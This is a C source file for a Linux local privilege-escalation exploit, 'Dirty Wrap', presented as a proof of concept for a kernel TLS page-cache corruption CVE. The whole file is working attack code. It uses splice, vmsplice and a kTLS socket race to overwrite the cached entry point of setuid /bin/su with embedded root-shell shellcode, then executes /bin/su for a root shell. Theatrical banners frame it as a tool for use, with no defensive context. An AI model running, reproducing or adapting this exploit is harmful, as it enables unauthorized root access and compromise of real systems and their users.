#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/tls.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <unistd.h>

#define TARGET     "/bin/su"
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif
#define PAGE_SIZE  4096

static const char BANNER[] =
	"\n"
	"+======================================================================+\n"
	"|                                                                      |\n"
	"|   D I R T Y  W R A P                                                 |\n"
	"|                                                                      |\n"
	"|                     CVE-2026-145930 PoC                              |\n"
	"|                                                                      |\n"
	"|                     Developed by ChrishSec                           |\n"
	"|            https://github.com/ChrishSec/DirtyWrap                    |\n"
	"|                                                                      |\n"
	"|              kTLS page-cache corruption local privesc                |\n"
	"|                                                                      |\n"
	"+======================================================================+\n"
	"\n";

static const unsigned char PAYLOAD[] = {
	0x31, 0xff,                                     /* xor edi, edi */
	0x6a, 0x69, 0x58,                               /* push 0x69; pop rax (setuid) */
	0x0f, 0x05,
	0x31, 0xd2,                                     /* xor edx, edx */
	0x52,
	0x48, 0xb8, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73,
	0x68, 0x00,                                     /* movabs rax, "/bin/sh\0" */
	0x50, 0x48, 0x89, 0xe7,
	0x52, 0x57, 0x48, 0x89, 0xe6,
	0x6a, 0x3b, 0x58, 0x0f, 0x05,                   /* execve("/bin/sh", ...) */
};
#define PAYLOAD_LEN (sizeof(PAYLOAD))

static unsigned char tls_crypto_info[40];

static int target_fd;
static off_t entry_off;
static int kt_sock;
static int pipe_r, pipe_w;
static int sp_a, sp_b;

static volatile int race_step;
static unsigned char race_buf[PAYLOAD_LEN + 1];
static size_t race_buf_len;

static void drama(const char *tag, const char *msg, unsigned ms)
{
	printf("%s %s\n", tag, msg);
	fflush(stdout);
	if (ms)
		usleep(ms * 1000);
}

static int load_tls_module(void)
{
	/* bonding.ko depends on tls; create a bond in a fresh user+net ns. */
	const char *cmd =
	    "aa-exec -p rpm unshare -Urn ip link add x type bond 2>/dev/null || "
	    "unshare -Urn ip link add x type bond 2>/dev/null";
	return system(cmd);
}

static off_t read_entry_offset(int fd)
{
	unsigned char ehdr[32];
	ssize_t n;

	n = pread(fd, ehdr, sizeof(ehdr), 0);
	if (n < 32) {
		perror("pread ehdr");
		exit(1);
	}
	if (ehdr[0] != 0x7f || ehdr[1] != 'E' || ehdr[2] != 'L' || ehdr[3] != 'F') {
		fprintf(stderr, "target is not ELF\n");
		exit(1);
	}
	return (off_t)le64toh(*(uint64_t *)(ehdr + 24));
}

static int first_wrong_byte(void)
{
	unsigned char cur[PAYLOAD_LEN];
	ssize_t n;
	size_t i;

	n = pread(target_fd, cur, PAYLOAD_LEN, entry_off);
	if (n != (ssize_t)PAYLOAD_LEN) {
		perror("pread payload compare");
		exit(1);
	}
	for (i = 0; i < PAYLOAD_LEN; i++) {
		if (cur[i] != PAYLOAD[i])
			return (int)i;
	}
	return -1;
}

static void flush_record(void)
{
	static const char z = 'Z';
	ssize_t r;
	char drain[1 << 20];

	send(kt_sock, &z, 1, 0);
	for (;;) {
		r = recv(kt_sock, drain, sizeof(drain), MSG_DONTWAIT);
		if (r <= 0) {
			if (r < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
				break;
			break;
		}
	}
}

static void setup_ktls_socket(void)
{
	struct sockaddr_in addr;
	socklen_t alen = sizeof(addr);

	kt_sock = socket(AF_INET, SOCK_STREAM, 0);
	if (kt_sock < 0) {
		perror("socket");
		exit(1);
	}
	memset(&addr, 0, sizeof(addr));
	addr.sin_family = AF_INET;
	addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	if (bind(kt_sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
		perror("bind");
		exit(1);
	}
	if (getsockname(kt_sock, (struct sockaddr *)&addr, &alen) < 0) {
		perror("getsockname");
		exit(1);
	}
	if (connect(kt_sock, (struct sockaddr *)&addr, alen) < 0) {
		perror("connect");
		exit(1);
	}
	drama("[~]", "Invoking tls kernel module (bonding dependency chain)...", 180);
	if (load_tls_module() != 0) {
		drama("[~]", "Module loader returned nonzero — tls may already be awake.", 80);
	}
	drama("[+]", "Attaching TCP_ULP: tls — kernel record path unlocked.", 120);
	if (setsockopt(kt_sock, SOL_TCP, TCP_ULP, "tls", 3) < 0) {
		perror("setsockopt TCP_ULP tls");
		exit(1);
	}
	memset(tls_crypto_info, 0, sizeof(tls_crypto_info));
	tls_crypto_info[0] = 0x03;
	tls_crypto_info[1] = 0x03;
	tls_crypto_info[2] = 0x33; /* TLS_CIPHER_AES_GCM_128 */
	drama("[+]", "TLS_TX crypto profile injected (forged GCM-128 session).", 120);
	if (setsockopt(kt_sock, SOL_TLS, TLS_TX, tls_crypto_info,
		       sizeof(tls_crypto_info)) < 0) {
		perror("setsockopt TLS_TX");
		exit(1);
	}
	drama("[!]", "kTLS socket armed. Scatter-gather ring is listening.", 100);
}

static void deterministic_write(int pos, int n)
{
	char adjacent[16];

	memset(adjacent, 'C', sizeof(adjacent));
	if (lseek(target_fd, entry_off + pos, SEEK_SET) < 0) {
		perror("lseek target");
		exit(1);
	}
	if (splice(target_fd, NULL, pipe_w, NULL, (size_t)n, 0) < 0) {
		perror("splice target->pipe");
		exit(1);
	}
	if (splice(pipe_r, NULL, kt_sock, NULL, (size_t)n, SPLICE_F_MORE) < 0) {
		perror("splice pipe->sock (su)");
		exit(1);
	}
	if (send(sp_a, adjacent, sizeof(adjacent), 0) != (ssize_t)sizeof(adjacent)) {
		perror("send adjacent");
		exit(1);
	}
	if (splice(sp_b, NULL, pipe_w, NULL, sizeof(adjacent), 0) < 0) {
		perror("splice pair->pipe");
		exit(1);
	}
	if (splice(pipe_r, NULL, kt_sock, NULL, sizeof(adjacent), SPLICE_F_MORE) < 0) {
		perror("splice pipe->sock (adjacent)");
		exit(1);
	}
	if (send(kt_sock, PAYLOAD + pos, (size_t)n, MSG_MORE) != (ssize_t)n) {
		perror("send payload");
		exit(1);
	}
}

static void *race_helper(void *arg)
{
	(void)arg;

	for (;;) {
		if (race_step == 1) {
			send(kt_sock, race_buf, 1, MSG_MORE);
			race_step = 2;
		} else if (race_step == 3) {
			send(kt_sock, race_buf, race_buf_len, MSG_MORE);
			race_step = 4;
		}
		sched_yield();
	}
	return NULL;
}

static void race_write(int pos, int n)
{
	int filler;
	char pad[16];
	unsigned char gadget_page[PAGE_SIZE];
	struct iovec iov = { .iov_base = gadget_page, .iov_len = 1 };

	n = n > 15 ? 15 : n;
	filler = 16 - n;
	race_buf[0] = 0x90;
	memcpy(race_buf + 1, PAYLOAD + pos, (size_t)n);
	race_buf_len = 1 + (size_t)n;

	race_step = 1;
	while (race_step != 2)
		sched_yield();

	memset(pad, 'C', (size_t)filler);
	if (send(sp_a, pad, (size_t)filler, 0) != filler) {
		perror("send filler");
		exit(1);
	}
	if (lseek(target_fd, entry_off + pos, SEEK_SET) < 0) {
		perror("lseek target");
		exit(1);
	}
	if (splice(target_fd, NULL, pipe_w, NULL, (size_t)n, 0) < 0) {
		perror("splice target");
		exit(1);
	}
	if (splice(sp_b, NULL, pipe_w, NULL, (size_t)filler, 0) < 0) {
		perror("splice filler");
		exit(1);
	}
	if (vmsplice(pipe_w, &iov, 1, 0) < 0) {
		perror("vmsplice");
		exit(1);
	}
	race_step = 3;
	if (splice(pipe_r, NULL, kt_sock, NULL, (size_t)(n + filler + 1), 0) < 0) {
		perror("splice race->sock");
		exit(1);
	}
	while (race_step != 4)
		sched_yield();
	race_step = 0;
}

int main(void)
{
	int pos;
	int deterministic = 1;
	int pass = 0;
	int switched_route = 0;
	pthread_t helper;

	fputs(BANNER, stdout);
	drama("[*]", "INITIATING DIRTY WRAP SEQUENCE...", 200);
	printf("[*] Operator UID: %d  |  Objective: root via %s\n", getuid(), TARGET);
	drama("[~]", "Bypassing filesystem write permissions (page-cache only)...", 150);

	target_fd = open(TARGET, O_RDONLY);
	if (target_fd < 0) {
		perror("open " TARGET);
		return 1;
	}
	drama("[+]", "TARGET ACQUIRED — read-only handle opened on privilege binary.", 120);

	entry_off = read_entry_offset(target_fd);
	printf("[+] ELF entry mapped @ file offset 0x%lx\n", (unsigned long)entry_off);
	drama("[~]", "Calibrating shellcode graft for setuid entry hijack...", 100);

	{
		int pipefd[2];

		if (pipe(pipefd) < 0) {
			perror("pipe");
			return 1;
		}
		pipe_r = pipefd[0];
		pipe_w = pipefd[1];
	}
	{
		int p[2];
		if (socketpair(AF_UNIX, SOCK_STREAM, 0, p) < 0) {
			perror("socketpair");
			return 1;
		}
		sp_a = p[0];
		sp_b = p[1];
	}
	drama("[+]", "Covert pipe + socketpair bridges online.", 90);

	drama("[~]", "Spawning loopback TCP tunnel for kernel TLS ingestion...", 100);
	setup_ktls_socket();

	race_step = 0;
	if (pthread_create(&helper, NULL, race_helper, NULL) != 0) {
		perror("pthread_create");
		return 1;
	}
	drama("[+]", "Shadow thread deployed (race-vector standby).", 80);

	pos = first_wrong_byte();
	while (pos >= 0) {
		int n = PAYLOAD_LEN - pos;
		int page_left = PAGE_SIZE - (int)((entry_off + pos) % PAGE_SIZE);
		int nxt;

		if (n > page_left)
			n = page_left;

		pass++;
		if (pass == 1)
			drama("[!]", "ENGAGING CURSOR WRAP — splice → coalesce → corrupt.", 120);
		else
			printf("[~] Injection pass %d — bytes %d..%d\n", pass, pos, pos + n - 1);

		if (deterministic)
			deterministic_write(pos, n);
		else
			race_write(pos, n);

		flush_record();

		nxt = first_wrong_byte();
		if (deterministic && nxt == pos) {
			if (!switched_route) {
				drama("[!]",
				      "Deterministic path stalled — switching to TIMING ATTACK mode.",
				      150);
				switched_route = 1;
			}
			deterministic = 0;
		}
		if (nxt >= 0 && nxt != pos)
			drama("[+]", "Page-cache mutation confirmed in volatile memory.", 60);
		pos = nxt;
	}

	drama("[!!!]", "PAYLOAD COMPLETE — /bin/su now runs your code from cache.", 200);
	drama("[*]", "Invoking setuid root binary... elevation imminent.", 150);
	printf("\n");
	printf("+-------------------------------------------------------------------+\n");
	printf("|  ACCESS GRANTED — ROOT PRIVILEGES OBTAINED                        |\n");
	printf("|  Welcome to the mainframe. Shell incoming.                        |\n");
	printf("+-------------------------------------------------------------------+\n\n");
	fflush(stdout);

	execl(TARGET, TARGET, (char *)NULL);
	perror("execl " TARGET);
	return 1;
}
